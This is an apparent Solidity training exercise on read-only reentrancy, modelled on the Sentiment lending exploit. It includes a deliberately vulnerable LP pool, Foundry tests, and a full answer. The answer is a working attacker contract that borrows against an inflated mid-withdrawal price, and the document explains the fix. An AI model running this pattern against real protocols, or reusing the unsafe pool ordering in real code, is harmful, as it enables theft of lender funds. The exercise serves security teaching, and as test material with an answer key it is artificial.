# Problem 1302: Read-Only Reentrancy, Borrowing Against a Price Read Mid-Withdrawal

- **Difficulty:** Medium
- **Topics:** read-only reentrancy, inconsistent state in `view` functions, LP token pricing, lending collateral, ETH callbacks, Foundry exploit tests
- **Source:** Original · [Sentiment: post-mortem of the 4 April 2023 incident](https://hackmd.io/@sentimentxyz/SJCySo1z2), [Balancer forum: Reentrancy Vulnerability Scope Expanded](https://forum.balancer.fi/t/reentrancy-vulnerability-scope-expanded/4345), [SWC-107: Reentrancy](https://swcregistry.io/docs/SWC-107)

## Real-world context

**From interviews:** a security take-home tells candidates to "Look through DeFi exploits within the last 18 months", pick one, and build a proof of concept for it ([Olympix take-home: exploit and PoC](https://github.com/HenryLodge/Olympix-Take-Home)).

Read-only reentrancy is a typical pick for that kind of task: the pool is locked against reentrant
writes, so reviewers forget that a protocol reading the pool's `view` price from a callback sees
numbers that are half updated. Auditors write this PoC to show that a price source is unsafe to read
while the pool is in the middle of a call.

## Problem

On 4 April 2023 the lending protocol Sentiment lost funds this way. Its post-mortem says that a
Balancer pool burns the LP tokens and sends the funds before it updates its internal balances, and
that the pool's low-level ETH transfer lets the caller run code in that window. The LP token price
that Sentiment used for collateral, computed from the reduced token supply and the not yet reduced
balances, was about 16 times too high. The code below is a small model of that mechanism (code and
amounts are simplified, this is not the Balancer code).

- `EthLpPool1302` (given) holds ETH. `deposit()` mints LP tokens (an OpenZeppelin `ERC20`) in
  proportion to the recorded `reserve`; `withdraw(shares)` computes the ETH owed, **burns the shares
  first, sends the ETH with a low-level `call`, and only then reduces `reserve`**. Both functions
  carry a `nonReentrant` lock, so the pool cannot be re-entered, but the `view` function
  `lpPrice() = reserve * 1e18 / totalSupply()` has no lock (it returns `1e18` while the supply is
  zero). During the payout the supply is already smaller and `reserve` is not, so the price is too
  high.
- `LpLender1302` (given) accepts LP tokens as collateral (`depositCollateral(shares)`) and lends the
  `StableToken1302` stablecoin. One ETH is worth 2,000 stable units (`ETH_USD`), and a user may borrow up
  to 80% of the collateral value, valued at the **current** `pool.lpPrice()`:
  `value = shares * lpPrice / 1e18 * ETH_USD`, `limit = value * 8000 / 10_000`. `maxBorrow(user)`
  returns `limit - debt` (0 if the debt is larger) and `borrow(amount)` reverts with
  `BorrowTooLarge(amount, maxBorrow)` above it.

Write `ReadOnlyReentrancyAttacker1302`. The constructor (given) stores `pool` and `lender`.

- `attack(uint256 collateralShares)` is `payable`. It (1) deposits `msg.value` into the pool,
  (2) approves the lender and deposits `collateralShares` LP tokens as collateral, and (3) withdraws
  **all its remaining LP tokens** from the pool with `withdraw`.
- `receive()` runs when the pool pays out. It stores `pool.lpPrice()` in `priceSeenInCallback`, stores
  `lender.maxBorrow(address(this))` in `borrowed`, and then borrows exactly that amount from the
  lender.

The attacker never repays. When the withdrawal finishes, `reserve` is reduced, the price falls back
and the loan is far larger than its collateral is worth.

## Examples

```text
pool: alice has deposited 90 ETH (90 LP tokens, price 1 ETH per LP token); the lender holds 1,000,000 stable
mallory calls attacker.attack{value: 910 ETH}(10 LP tokens as collateral):
  the attacker owns 910 LP tokens, locks 10, withdraws 900: the pool owes 900 ETH
  inside receive(): totalSupply = 100 LP, reserve = 1000 ETH -> lpPrice() = 10 ETH per LP token
                    collateral value = 10 * 10 * 2000 = 200,000 -> borrow 80% = 160,000 stable
  after the call:   reserve = 100 ETH, supply = 100 LP -> lpPrice() = 1 ETH per LP token
                    the 10 locked LP tokens are worth 20,000 stable, the debt is 160,000
```

## Constraints

- ETH and LP amounts in the tests stay below 2^96 wei. The attacker contract only receives ETH from
  the pool, and the lender always has enough stable tokens to pay the loan.

## Hints

1. The pool refuses a second call to `withdraw` or `deposit` while it is paying out, but it cannot
   stop you from calling other contracts. Which contract reads the pool's price?
2. `lender.maxBorrow` reads `pool.lpPrice()` when it is called. Call it inside `receive()`, not
   before the withdrawal.
3. Collateral must already be locked in the lender before the withdrawal starts.

## Starter code

Write your code in [`solidity/src/practice/p1302_read_only_reentrancy_price.sol`](../solidity/src/practice/p1302_read_only_reentrancy_price.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1302_read_only_reentrancy_price.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

/// Given: the stablecoin the lender hands out (18 decimals, free `mint`).
contract StableToken1302 is ERC20 {
    constructor() ERC20("Stable", "USDS") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: an ETH pool whose LP token price is a `view` that is wrong while `withdraw` pays out.
contract EthLpPool1302 is ERC20 {
    error Reentrancy();
    error TransferFailed();
    error ZeroDeposit();

    uint256 public reserve;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    constructor() ERC20("Pool LP", "pLP") {}

    function deposit() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroDeposit();
        uint256 supply = totalSupply();
        minted = supply == 0 ? msg.value : msg.value * supply / reserve;
        reserve += msg.value;
        _mint(msg.sender, minted);
    }

    function withdraw(uint256 shares) external nonReentrant {
        uint256 ethOut = shares * reserve / totalSupply();
        _burn(msg.sender, shares);
        (bool ok,) = msg.sender.call{value: ethOut}("");
        if (!ok) revert TransferFailed();
        reserve -= ethOut;
    }

    /// ETH (in wei) that one whole LP token (1e18 units) is worth.
    function lpPrice() public view returns (uint256) {
        uint256 supply = totalSupply();
        return supply == 0 ? 1e18 : reserve * 1e18 / supply;
    }
}

/// Given: lends stable tokens against LP tokens valued at the pool's current `lpPrice()`.
contract LpLender1302 {
    using SafeERC20 for IERC20;

    error BorrowTooLarge(uint256 requested, uint256 available);

    uint256 public constant ETH_USD = 2_000;
    uint256 public constant LTV_BPS = 8_000;

    EthLpPool1302 public immutable pool;
    IERC20 public immutable stable;
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;

    constructor(EthLpPool1302 pool_, IERC20 stable_) {
        pool = pool_;
        stable = stable_;
    }

    function depositCollateral(uint256 shares) external {
        collateral[msg.sender] += shares;
        IERC20(address(pool)).safeTransferFrom(msg.sender, address(this), shares);
    }

    function collateralValue(address user) public view returns (uint256) {
        return collateral[user] * pool.lpPrice() / 1e18 * ETH_USD;
    }

    function maxBorrow(address user) public view returns (uint256) {
        uint256 limit = collateralValue(user) * LTV_BPS / 10_000;
        return limit > debt[user] ? limit - debt[user] : 0;
    }

    function isHealthy(address user) external view returns (bool) {
        return debt[user] <= collateralValue(user) * LTV_BPS / 10_000;
    }

    function borrow(uint256 amount) external {
        uint256 available = maxBorrow(msg.sender);
        if (amount > available) revert BorrowTooLarge(amount, available);
        debt[msg.sender] += amount;
        stable.safeTransfer(msg.sender, amount);
    }
}

/// Exploit: borrow from the lender inside the pool's ETH callback, while `lpPrice()` is inflated.
contract ReadOnlyReentrancyAttacker1302 {
    EthLpPool1302 public immutable pool;
    LpLender1302 public immutable lender;
    uint256 public priceSeenInCallback;
    uint256 public borrowed;

    constructor(EthLpPool1302 pool_, LpLender1302 lender_) {
        pool = pool_;
        lender = lender_;
    }

    function attack(uint256 collateralShares) external payable {
        revert("Write your solution here");
    }

    receive() external payable {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract ReadOnlyReentrancyTest1302 is Test {
    EthLpPool1302 internal pool;
    LpLender1302 internal lender;
    StableToken1302 internal stable;
    ReadOnlyReentrancyAttacker1302 internal attacker;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal mallory = makeAddr("mallory");

    uint256 internal constant LENDER_LIQUIDITY = 1_000_000 ether;

    function setUp() public {
        stable = new StableToken1302();
        pool = new EthLpPool1302();
        lender = new LpLender1302(pool, IERC20(address(stable)));
        stable.mint(address(lender), LENDER_LIQUIDITY);
        attacker = new ReadOnlyReentrancyAttacker1302(pool, lender);

        vm.deal(alice, 90 ether);
        vm.prank(alice);
        pool.deposit{value: 90 ether}();
    }

    function _attack(uint256 collateralShares) internal {
        vm.deal(mallory, 910 ether);
        vm.prank(mallory);
        attacker.attack{value: 910 ether}(collateralShares);
    }

    function test_the_pool_price_is_ten_times_too_high_inside_the_callback() public {
        assertEq(pool.lpPrice(), 1 ether);
        _attack(10 ether);

        assertEq(attacker.priceSeenInCallback(), 10 ether);
        assertEq(pool.lpPrice(), 1 ether);
        assertEq(pool.reserve(), 100 ether);
        assertEq(pool.totalSupply(), 100 ether);
    }

    function test_the_attacker_borrows_160k_against_collateral_worth_20k() public {
        _attack(10 ether);

        assertEq(attacker.borrowed(), 160_000 ether);
        assertEq(stable.balanceOf(address(attacker)), 160_000 ether);
        assertEq(lender.debt(address(attacker)), 160_000 ether);
        assertEq(stable.balanceOf(address(lender)), LENDER_LIQUIDITY - 160_000 ether);
        // the attacker keeps the ETH it withdrew and only loses the 10 locked LP tokens
        assertEq(address(attacker).balance, 900 ether);
        assertEq(lender.collateral(address(attacker)), 10 ether);
    }

    function test_the_loan_is_underwater_at_the_true_price_while_honest_limits_hold() public {
        _attack(10 ether);

        assertEq(lender.collateralValue(address(attacker)), 20_000 ether);
        assertFalse(lender.isHealthy(address(attacker)));
        assertEq(lender.maxBorrow(address(attacker)), 0);
        assertEq(lender.debt(address(attacker)) - lender.collateralValue(address(attacker)), 140_000 ether);

        // an honest user with the same collateral may borrow only 16,000 stable units
        vm.deal(bob, 10 ether);
        vm.startPrank(bob);
        pool.deposit{value: 10 ether}();
        pool.approve(address(lender), 10 ether);
        lender.depositCollateral(10 ether);
        vm.expectRevert(abi.encodeWithSelector(LpLender1302.BorrowTooLarge.selector, 16_001 ether, 16_000 ether));
        lender.borrow(16_001 ether);
        lender.borrow(16_000 ether);
        vm.stopPrank();
        assertEq(stable.balanceOf(bob), 16_000 ether);
    }

    function test_the_pool_itself_stays_solvent_and_the_loss_lands_on_the_lender() public {
        _attack(10 ether);

        vm.prank(alice);
        pool.withdraw(90 ether);
        assertEq(alice.balance, 90 ether);
        assertEq(pool.reserve(), 10 ether);
        assertEq(pool.totalSupply(), 10 ether);
        assertEq(IERC20(address(pool)).balanceOf(address(lender)), 10 ether);
    }

    function testFuzz_the_borrowed_amount_follows_the_inflated_price(uint96 collateralShares) public {
        uint256 shares = bound(collateralShares, 1 ether, 20 ether);
        _attack(shares);

        // total supply is alice's 90 LP tokens plus the locked shares, the reserve is still 1000 ETH
        uint256 inflatedPrice = 1000 ether * 1e18 / (90 ether + shares);
        uint256 expectedBorrow = shares * inflatedPrice / 1e18 * 2_000 * 8_000 / 10_000;
        assertEq(attacker.priceSeenInCallback(), inflatedPrice);
        assertEq(attacker.borrowed(), expectedBorrow);
        assertEq(lender.debt(address(attacker)), expectedBorrow);
        assertEq(pool.lpPrice(), 1 ether);
        assertGt(lender.debt(address(attacker)), lender.collateralValue(address(attacker)));
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** the pool is consistent before and after `withdraw`, but not in the middle: the supply was
reduced first and the reserve is reduced last. A `view` function has no lock, so the lender can read
`lpPrice()` inside the callback and sees a price that no honest state ever had. The attacker uses the
callback to borrow against that price and keeps the loan. The fix can sit in either contract: the pool
updates `reserve` before it sends ETH (checks-effects-interactions), or the pool exposes a check that
reverts while its lock is held, which the lender (or the price oracle) calls before it reads the price.

**Solidity concepts:**

- ETH sent with `call{value: ...}("")` runs the recipient's `receive()` and forwards all gas
  ([address members](https://docs.soliditylang.org/en/latest/types.html#members-of-addresses)).
- A `view` function can be called by anyone at any time, also from a callback; a reentrancy lock on
  state-changing functions does not protect it
  ([view functions](https://docs.soliditylang.org/en/latest/contracts.html#view-functions)).
- Checks-effects-interactions applies to every variable another contract may read, not only to the
  balance of the caller
  ([security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html#use-the-checks-effects-interactions-pattern)).
- OpenZeppelin `ERC20` provides `_mint` and `_burn`, and `SafeERC20` wraps token transfers
  ([ERC20](https://docs.openzeppelin.com/contracts/5.x/erc20)).

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {SafeERC20} from "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";

/// Given: the stablecoin the lender hands out (18 decimals, free `mint`).
contract StableToken1302 is ERC20 {
    constructor() ERC20("Stable", "USDS") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

/// Given: an ETH pool whose LP token price is a `view` that is wrong while `withdraw` pays out.
contract EthLpPool1302 is ERC20 {
    error Reentrancy();
    error TransferFailed();
    error ZeroDeposit();

    uint256 public reserve;
    bool private _locked;

    modifier nonReentrant() {
        if (_locked) revert Reentrancy();
        _locked = true;
        _;
        _locked = false;
    }

    constructor() ERC20("Pool LP", "pLP") {}

    function deposit() external payable nonReentrant returns (uint256 minted) {
        if (msg.value == 0) revert ZeroDeposit();
        uint256 supply = totalSupply();
        minted = supply == 0 ? msg.value : msg.value * supply / reserve;
        reserve += msg.value;
        _mint(msg.sender, minted);
    }

    function withdraw(uint256 shares) external nonReentrant {
        uint256 ethOut = shares * reserve / totalSupply();
        _burn(msg.sender, shares);
        (bool ok,) = msg.sender.call{value: ethOut}("");
        if (!ok) revert TransferFailed();
        reserve -= ethOut;
    }

    /// ETH (in wei) that one whole LP token (1e18 units) is worth.
    function lpPrice() public view returns (uint256) {
        uint256 supply = totalSupply();
        return supply == 0 ? 1e18 : reserve * 1e18 / supply;
    }
}

/// Given: lends stable tokens against LP tokens valued at the pool's current `lpPrice()`.
contract LpLender1302 {
    using SafeERC20 for IERC20;

    error BorrowTooLarge(uint256 requested, uint256 available);

    uint256 public constant ETH_USD = 2_000;
    uint256 public constant LTV_BPS = 8_000;

    EthLpPool1302 public immutable pool;
    IERC20 public immutable stable;
    mapping(address => uint256) public collateral;
    mapping(address => uint256) public debt;

    constructor(EthLpPool1302 pool_, IERC20 stable_) {
        pool = pool_;
        stable = stable_;
    }

    function depositCollateral(uint256 shares) external {
        collateral[msg.sender] += shares;
        IERC20(address(pool)).safeTransferFrom(msg.sender, address(this), shares);
    }

    function collateralValue(address user) public view returns (uint256) {
        return collateral[user] * pool.lpPrice() / 1e18 * ETH_USD;
    }

    function maxBorrow(address user) public view returns (uint256) {
        uint256 limit = collateralValue(user) * LTV_BPS / 10_000;
        return limit > debt[user] ? limit - debt[user] : 0;
    }

    function isHealthy(address user) external view returns (bool) {
        return debt[user] <= collateralValue(user) * LTV_BPS / 10_000;
    }

    function borrow(uint256 amount) external {
        uint256 available = maxBorrow(msg.sender);
        if (amount > available) revert BorrowTooLarge(amount, available);
        debt[msg.sender] += amount;
        stable.safeTransfer(msg.sender, amount);
    }
}

/// Exploit: borrow from the lender inside the pool's ETH callback, while `lpPrice()` is inflated.
contract ReadOnlyReentrancyAttacker1302 {
    EthLpPool1302 public immutable pool;
    LpLender1302 public immutable lender;
    uint256 public priceSeenInCallback;
    uint256 public borrowed;

    constructor(EthLpPool1302 pool_, LpLender1302 lender_) {
        pool = pool_;
        lender = lender_;
    }

    function attack(uint256 collateralShares) external payable {
        pool.deposit{value: msg.value}();
        pool.approve(address(lender), collateralShares);
        lender.depositCollateral(collateralShares);
        pool.withdraw(pool.balanceOf(address(this)));
    }

    receive() external payable {
        priceSeenInCallback = pool.lpPrice();
        borrowed = lender.maxBorrow(address(this));
        lender.borrow(borrowed);
    }
}
```

Full tested solution: [`solidity/src/solutions/p1302_read_only_reentrancy_price.sol`](../solidity/src/solutions/p1302_read_only_reentrancy_price.sol)

</details>
